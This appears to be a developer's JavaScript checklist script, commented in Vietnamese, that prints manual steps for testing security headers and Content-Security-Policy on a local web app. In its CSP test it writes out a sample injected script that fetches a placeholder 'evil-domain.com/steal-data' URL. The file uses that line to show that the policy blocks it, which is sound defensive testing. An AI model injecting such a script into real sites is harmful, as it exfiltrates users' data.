// 🧪 Script để test Security Headers
// Chạy: npm run build && npm start
// Sau đó: curl -i http://localhost:3000

/\*\*

- SECURITY HEADERS CHECKLIST:
-
- ✅ Kiểm tra headers sau:
- 1.  X-Frame-Options: SAMEORIGIN
- 2.  X-Content-Type-Options: nosniff
- 3.  X-XSS-Protection: 1; mode=block
- 4.  Content-Security-Policy: ...
- 5.  Referrer-Policy: strict-origin-when-cross-origin
- 6.  Permissions-Policy: camera=(), microphone=(), geolocation=()
- 7.  Strict-Transport-Security: max-age=31536000
      \*/

// Test 1: Dùng curl
console.log(`
📋 TEST SECURITY HEADERS - CURL:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
$ curl -i http://localhost:3000

Kết quả sẽ hiển thị:

- HTTP/1.1 200 OK
- X-Frame-Options: SAMEORIGIN
- X-Content-Type-Options: nosniff
- Content-Security-Policy: ...
  `);

// Test 2: Check CSP
console.log(`
📋 TEST CONTENT-SECURITY-POLICY:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Mở DevTools (F12) → Console

Thử inject script (sẽ bị block):

<script>fetch('https://evil-domain.com/steal-data')</script>

Sẽ thấy error:
"Refused to connect to 'https://evil-domain.com/...'
because it violates the following
Content Security Policy directive"
`);

// Test 3: Check Image domains
console.log(`
📋 TEST IMAGE DOMAIN RESTRICTION:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
✅ ĐỦ ĐIỀU KIỆN (sẽ load):

- https://6965bf71f6de16bde44afe7d.mockapi.io/image.jpg
- http://localhost:3000/image.jpg

❌ KHÔNG ĐỦ ĐIỀU KIỆN (sẽ bị block):

- https://untrusted-domain.com/image.jpg
- http://example.com/image.jpg
  `);

// Test 4: Check Permissions
console.log(`
📋 TEST PERMISSIONS-POLICY:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Mở DevTools → Console

Thử gọi:
navigator.mediaDevices.getUserMedia({ audio: true })

Sẽ bị reject:
"Permission denied by Permissions-Policy"
`);

// Test 5: Online Security Scanner
console.log(`
📋 TEST ONLINE SECURITY HEADERS SCANNER:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

1. Deploy app lên production (hoặc expose localhost)
2. Vào: https://securityheaders.com/
3. Nhập URL
4. Xem security score

Mục tiêu: A+ Grade ✅
`);

// Test 6: CSP Violation Report
console.log(`
📋 TEST CSP VIOLATIONS:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Mở DevTools → Network

Thêm vào HTML:
<img src="https://evil-domain.com/image.jpg" />

Sẽ thấy trong Network:
GET /api/csp-report (POST request)
→ Server log CSP violation
`);
